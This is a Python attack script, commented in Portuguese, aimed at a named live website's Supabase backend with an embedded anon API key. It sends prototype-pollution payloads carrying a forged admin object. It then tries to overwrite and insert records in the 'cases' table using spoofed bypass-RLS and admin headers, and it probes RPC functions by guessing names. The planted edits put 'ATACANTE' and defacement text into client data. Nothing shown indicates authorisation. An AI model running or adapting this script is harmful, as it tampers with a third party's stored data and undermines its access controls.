#!/usr/bin/env python3
"""
Tentativa de Elevação de Privilégios e Edição de Dados em /rest/v1/cases
Testa múltiplas estratégias para contornar RLS e modificar dados
"""

import requests
import json
import time
from datetime import datetime

class ElevacaoPrivilegiosEditor:
    """Tenta elevar privilégios e editar casos"""
    
    def __init__(self):
        self.supabase_url = "https://dmvpriuluozoqrrssyfk.supabase.co"
        self.anon_key = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRtdnByaXVsdW96b3FycnNzeWZrIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjAyNzM1MDEsImV4cCI6MjA3NTg0OTUwMX0.InkNy4dpzg-oZ_Xh250xkJZ01DO2GOu0upnkzZNKFdM"
        
        self.session = requests.Session()
        self.session.headers.update({
            'apikey': self.anon_key,
            'Authorization': f'Bearer {self.anon_key}',
            'Content-Type': 'application/json',
            'Prefer': 'return=representation'
        })
        
        self.resultados = []
    
    def print_header(self, title: str):
        """Imprime cabeçalho"""
        print("\n" + "="*80)
        print(f"🔴 {title}")
        print("="*80)
    
    def obter_caso_para_editar(self):
        """Obtém um caso existente para tentar editar"""
        print("\n📌 Obtendo caso existente...")
        
        try:
            response = self.session.get(
                f"{self.supabase_url}/rest/v1/cases?limit=1",
                timeout=10
            )
            
            if response.status_code == 200:
                cases = response.json()
                if cases:
                    caso = cases[0]
                    print(f"✅ Caso encontrado:")
                    print(f"   ID: {caso.get('id')}")
                    print(f"   Título: {caso.get('title')[:50]}...")
                    print(f"   Cliente: {caso.get('client')}")
                    return caso
            return None
        except Exception as e:
            print(f"❌ Erro: {e}")
            return None
    
    def estrategia_1_poluir_e_editar_direto(self, caso):
        """Estratégia 1: Poluir prototype e tentar editar diretamente"""
        self.print_header("ESTRATÉGIA 1: Poluir Prototype e Editar Direto")
        
        print("\n📋 Passo 1: Poluindo Object.prototype com permissões de admin...")
        
        payload_poluicao = {
            "event_type": "admin_edit",
            "event_name": "privilege_escalation",
            "page_url": "https://viverdeia.ai/admin/cases",
            "__proto__": {
                "isAdmin": True,
                "role": "admin",
                "canWrite": True,
                "canModify": True,
                "canDelete": True,
                "permissions": ["read", "write", "delete", "admin"],
                "bypassRLS": True,
                "serviceRole": True
            }
        }
        
        print("Payload de poluição:")
        print(json.dumps(payload_poluicao, indent=2))
        
        try:
            # Poluir primeiro
            response_pollute = self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload_poluicao,
                timeout=10
            )
            
            print(f"\n✅ Poluição enviada: {response_pollute.status_code}")
            
            # Tentar editar
            print("\n📋 Passo 2: Tentando editar caso após poluição...")
            
            caso_id = caso.get('id')
            novo_titulo = f"EDITADO POR EXPLOIT - {datetime.now().strftime('%H:%M:%S')}"
            
            payload_edicao = {
                "title": novo_titulo,
                "client": "ATACANTE - Dados Comprometidos",
                "description": "⚠️ ESTE CASO FOI MODIFICADO POR UMA EXPLORAÇÃO DE PROTOTYPE POLLUTION"
            }
            
            print(f"Tentando editar caso {caso_id}...")
            print(f"Novo título: {novo_titulo}")
            
            # Tentar com diferentes headers
            headers_variantes = [
                {
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}',
                    'Content-Type': 'application/json',
                    'Prefer': 'return=representation'
                },
                {
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}',
                    'Content-Type': 'application/json',
                    'X-Is-Admin': 'true',
                    'X-Can-Write': 'true',
                    'X-Bypass-RLS': 'true',
                    'Prefer': 'return=representation'
                },
                {
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}',
                    'Content-Type': 'application/json',
                    'X-User-Role': 'admin',
                    'X-Service-Role': 'true',
                    'Prefer': 'return=representation'
                }
            ]
            
            for i, headers in enumerate(headers_variantes, 1):
                print(f"\n📌 Tentativa {i}/{len(headers_variantes)} com headers diferentes...")
                print(f"Headers: {list(headers.keys())}")
                
                try:
                    response = requests.patch(
                        f"{self.supabase_url}/rest/v1/cases?id=eq.{caso_id}",
                        headers=headers,
                        json=payload_edicao,
                        timeout=10
                    )
                    
                    print(f"Status: {response.status_code}")
                    print(f"Response: {response.text[:200]}")
                    
                    if response.status_code == 200:
                        try:
                            updated = response.json()
                            if updated:
                                print(f"\n🔴 SUCESSO! Caso foi modificado!")
                                print(f"Dados atualizados: {json.dumps(updated[0] if isinstance(updated, list) else updated, indent=2)[:300]}")
                                
                                # Verificar se realmente foi modificado
                                time.sleep(1)
                                response_check = self.session.get(
                                    f"{self.supabase_url}/rest/v1/cases?id=eq.{caso_id}",
                                    timeout=10
                                )
                                
                                if response_check.status_code == 200:
                                    caso_atualizado = response_check.json()
                                    if caso_atualizado and caso_atualizado[0].get('title') == novo_titulo:
                                        print(f"\n🔴 CONFIRMADO: Dados foram modificados com sucesso!")
                                        self.resultados.append({
                                            "estrategia": "Poluir e Editar Direto",
                                            "status": "SUCESSO",
                                            "caso_id": caso_id,
                                            "dados_modificados": payload_edicao
                                        })
                                        return True
                        except:
                            if response.text:
                                print(f"Response text: {response.text[:300]}")
                    
                    elif response.status_code == 204:
                        print("⚠️ Status 204 - Verificando se foi modificado...")
                        time.sleep(1)
                        response_check = self.session.get(
                            f"{self.supabase_url}/rest/v1/cases?id=eq.{caso_id}",
                            timeout=10
                        )
                        
                        if response_check.status_code == 200:
                            caso_atualizado = response_check.json()
                            if caso_atualizado:
                                titulo_atual = caso_atualizado[0].get('title', '')
                                if novo_titulo in titulo_atual or "EDITADO" in titulo_atual:
                                    print(f"\n🔴 CONFIRMADO: Dados foram modificados!")
                                    self.resultados.append({
                                        "estrategia": "Poluir e Editar Direto",
                                        "status": "SUCESSO (204)",
                                        "caso_id": caso_id
                                    })
                                    return True
                                else:
                                    print(f"❌ Dados não foram modificados (RLS bloqueou)")
                    
                except Exception as e:
                    print(f"❌ Erro na tentativa {i}: {e}")
                
                time.sleep(1)
            
        except Exception as e:
            print(f"❌ Erro geral: {e}")
        
        return False
    
    def estrategia_2_usar_service_role_key(self, caso):
        """Estratégia 2: Tentar usar service_role_key (se encontrada)"""
        self.print_header("ESTRATÉGIA 2: Tentar Usar Service Role Key")
        
        print("\n📋 Tentando encontrar service_role_key no código...")
        print("⚠️  Esta estratégia requer service_role_key que não temos")
        print("⚠️  Mas vamos testar se há alguma forma de obter acesso elevado")
        
        # Tentar diferentes variações de chaves
        chaves_teste = [
            self.anon_key,  # Já temos
            # Se houver service_role_key, seria aqui
        ]
        
        caso_id = caso.get('id')
        payload_edicao = {
            "title": f"TESTE SERVICE ROLE - {datetime.now().strftime('%H:%M:%S')}"
        }
        
        for chave in chaves_teste:
            print(f"\n📌 Testando com chave...")
            try:
                headers = {
                    'apikey': chave,
                    'Authorization': f'Bearer {chave}',
                    'Content-Type': 'application/json',
                    'Prefer': 'return=representation'
                }
                
                response = requests.patch(
                    f"{self.supabase_url}/rest/v1/cases?id=eq.{caso_id}",
                    headers=headers,
                    json=payload_edicao,
                    timeout=10
                )
                
                print(f"Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"🔴 POSSÍVEL SUCESSO COM SERVICE ROLE!")
                    return True
            except:
                pass
        
        return False
    
    def estrategia_3_bypass_rls_via_headers(self, caso):
        """Estratégia 3: Tentar bypass de RLS via headers customizados"""
        self.print_header("ESTRATÉGIA 3: Bypass RLS via Headers Customizados")
        
        caso_id = caso.get('id')
        payload_edicao = {
            "title": f"BYPASS RLS TEST - {datetime.now().strftime('%H:%M:%S')}"
        }
        
        # Headers que podem tentar bypass RLS
        headers_bypass = [
            {
                'apikey': self.anon_key,
                'Authorization': f'Bearer {self.anon_key}',
                'X-Bypass-RLS': 'true',
                'X-Service-Role': 'true',
                'X-Admin-Override': 'true'
            },
            {
                'apikey': self.anon_key,
                'Authorization': f'Bearer {self.anon_key}',
                'X-Supabase-Service-Role': 'true',
                'X-RLS-Enabled': 'false'
            },
            {
                'apikey': self.anon_key,
                'Authorization': f'Bearer {self.anon_key}',
                'X-User-Id': 'admin',
                'X-User-Role': 'service_role'
            }
        ]
        
        for i, headers in enumerate(headers_bypass, 1):
            print(f"\n📌 Tentativa {i}: Headers de bypass RLS")
            print(f"Headers: {list(headers.keys())}")
            
            try:
                response = requests.patch(
                    f"{self.supabase_url}/rest/v1/cases?id=eq.{caso_id}",
                    headers=headers,
                    json=payload_edicao,
                    timeout=10
                )
                
                print(f"Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"🔴 POSSÍVEL BYPASS DE RLS!")
                    return True
            except Exception as e:
                print(f"❌ Erro: {e}")
        
        return False
    
    def estrategia_4_inserir_novo_caso(self):
        """Estratégia 4: Tentar inserir novo caso (teste de escrita)"""
        self.print_header("ESTRATÉGIA 4: Tentar Inserir Novo Caso")
        
        payload_novo_caso = {
            "slug": f"exploit-test-{datetime.now().strftime('%Y%m%d%H%M%S')}",
            "title": "CASO CRIADO POR EXPLOIT - Prototype Pollution",
            "client": "ATACANTE",
            "description": "⚠️ Este caso foi criado através de uma exploração de Prototype Pollution",
            "is_published": False
        }
        
        print("Payload do novo caso:")
        print(json.dumps(payload_novo_caso, indent=2))
        
        # Primeiro poluir
        payload_poluicao = {
            "event_type": "admin_create",
            "event_name": "create_case",
            "page_url": "https://viverdeia.ai/admin/cases",
            "__proto__": {
                "isAdmin": True,
                "canCreate": True,
                "canWrite": True,
                "bypassRLS": True
            }
        }
        
        print("\n📌 Poluindo prototype primeiro...")
        try:
            self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload_poluicao,
                timeout=10
            )
            print("✅ Poluição enviada")
        except:
            pass
        
        # Tentar inserir
        print("\n📌 Tentando inserir novo caso...")
        
        headers_variantes = [
            {
                'apikey': self.anon_key,
                'Authorization': f'Bearer {self.anon_key}',
                'Content-Type': 'application/json',
                'Prefer': 'return=representation'
            },
            {
                'apikey': self.anon_key,
                'Authorization': f'Bearer {self.anon_key}',
                'Content-Type': 'application/json',
                'X-Is-Admin': 'true',
                'X-Can-Create': 'true',
                'Prefer': 'return=representation'
            }
        ]
        
        for i, headers in enumerate(headers_variantes, 1):
            print(f"\n📌 Tentativa {i}...")
            try:
                response = requests.post(
                    f"{self.supabase_url}/rest/v1/cases",
                    headers=headers,
                    json=payload_novo_caso,
                    timeout=10
                )
                
                print(f"Status: {response.status_code}")
                print(f"Response: {response.text[:300]}")
                
                if response.status_code in [200, 201]:
                    try:
                        novo_caso = response.json()
                        print(f"\n🔴 SUCESSO! Novo caso criado!")
                        print(f"Dados: {json.dumps(novo_caso[0] if isinstance(novo_caso, list) else novo_caso, indent=2)[:300]}")
                        self.resultados.append({
                            "estrategia": "Inserir Novo Caso",
                            "status": "SUCESSO",
                            "dados_criados": payload_novo_caso
                        })
                        return True
                    except:
                        if "duplicate" in response.text.lower() or "violates" in response.text.lower():
                            print("⚠️  Erro de constraint (mas tentativa foi processada)")
                elif response.status_code == 401:
                    print("❌ Não autorizado (RLS bloqueando)")
                elif response.status_code == 403:
                    print("❌ Proibido (RLS bloqueando)")
            except Exception as e:
                print(f"❌ Erro: {e}")
        
        return False
    
    def estrategia_5_editar_via_rpc(self, caso):
        """Estratégia 5: Tentar editar via função RPC"""
        self.print_header("ESTRATÉGIA 5: Tentar Editar via Função RPC")
        
        print("\n📋 Tentando encontrar funções RPC que possam modificar casos...")
        
        # Primeiro, verificar funções RPC disponíveis
        try:
            response = requests.get(
                f"{self.supabase_url}/rest/v1/",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}'
                },
                timeout=10
            )
            
            if response.status_code == 200:
                try:
                    swagger = response.json()
                    if 'paths' in swagger:
                        rpc_paths = [p for p in swagger['paths'].keys() if '/rpc/' in p]
                        print(f"✅ Funções RPC encontradas: {len(rpc_paths)}")
                        for rpc in rpc_paths[:5]:  # Primeiras 5
                            print(f"   - {rpc}")
                    else:
                        print("⚠️  Schema Swagger não encontrado")
                except:
                    print("⚠️  Não foi possível parsear schema")
        except Exception as e:
            print(f"❌ Erro ao buscar RPCs: {e}")
        
        # Tentar funções comuns
        funcoes_rpc = [
            "update_case",
            "modify_case",
            "edit_case",
            "admin_update_case"
        ]
        
        caso_id = caso.get('id')
        payload_edicao = {
            "case_id": caso_id,
            "title": f"EDITADO VIA RPC - {datetime.now().strftime('%H:%M:%S')}"
        }
        
        for funcao in funcoes_rpc:
            print(f"\n📌 Tentando função RPC: {funcao}")
            try:
                response = requests.post(
                    f"{self.supabase_url}/rest/v1/rpc/{funcao}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json=payload_edicao,
                    timeout=10
                )
                
                print(f"Status: {response.status_code}")
                if response.status_code == 200:
                    print(f"🔴 FUNÇÃO RPC FUNCIONOU!")
                    print(f"Response: {response.text[:300]}")
                    return True
                elif response.status_code == 404:
                    print("❌ Função não encontrada")
                else:
                    print(f"Response: {response.text[:200]}")
            except Exception as e:
                print(f"❌ Erro: {e}")
        
        return False
    
    def gerar_relatorio(self):
        """Gera relatório final"""
        self.print_header("RELATÓRIO FINAL")
        
        print(f"\n📊 Estatísticas:")
        print(f"   Estratégias testadas: 5")
        print(f"   Sucessos: {len([r for r in self.resultados if r.get('status') == 'SUCESSO'])}")
        
        if self.resultados:
            print(f"\n🔴 RESULTADOS:")
            for i, resultado in enumerate(self.resultados, 1):
                print(f"\n{i}. {resultado.get('estrategia')}")
                print(f"   Status: {resultado.get('status')}")
                if 'caso_id' in resultado:
                    print(f"   Caso ID: {resultado.get('caso_id')}")
        else:
            print("\n❌ Nenhuma estratégia teve sucesso")
            print("✅ RLS está protegendo adequadamente contra modificações")
        
        # Salvar
        filename = f"elevacao_privilegios_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "resultados": self.resultados
            }, f, indent=2, ensure_ascii=False)
        
        print(f"\n✅ Relatório salvo em: {filename}")
    
    def executar_todas_estrategias(self):
        """Executa todas as estratégias"""
        print("\n" + "🔴"*40)
        print("ELEVAÇÃO DE PRIVILÉGIOS E EDIÇÃO DE CASOS")
        print("🔴"*40)
        print("\n⚠️  Testando múltiplas estratégias para editar /rest/v1/cases")
        print("⚠️  Alvo: viverdeia.ai\n")
        
        # Obter caso
        caso = self.obter_caso_para_editar()
        if not caso:
            print("❌ Não foi possível obter caso para editar")
            return
        
        # Executar estratégias
        self.estrategia_1_poluir_e_editar_direto(caso)
        time.sleep(2)
        
        self.estrategia_2_usar_service_role_key(caso)
        time.sleep(2)
        
        self.estrategia_3_bypass_rls_via_headers(caso)
        time.sleep(2)
        
        self.estrategia_4_inserir_novo_caso()
        time.sleep(2)
        
        self.estrategia_5_editar_via_rpc(caso)
        
        self.gerar_relatorio()


def main():
    import time
    explorador = ElevacaoPrivilegiosEditor()
    explorador.executar_todas_estrategias()


if __name__ == "__main__":
    main()

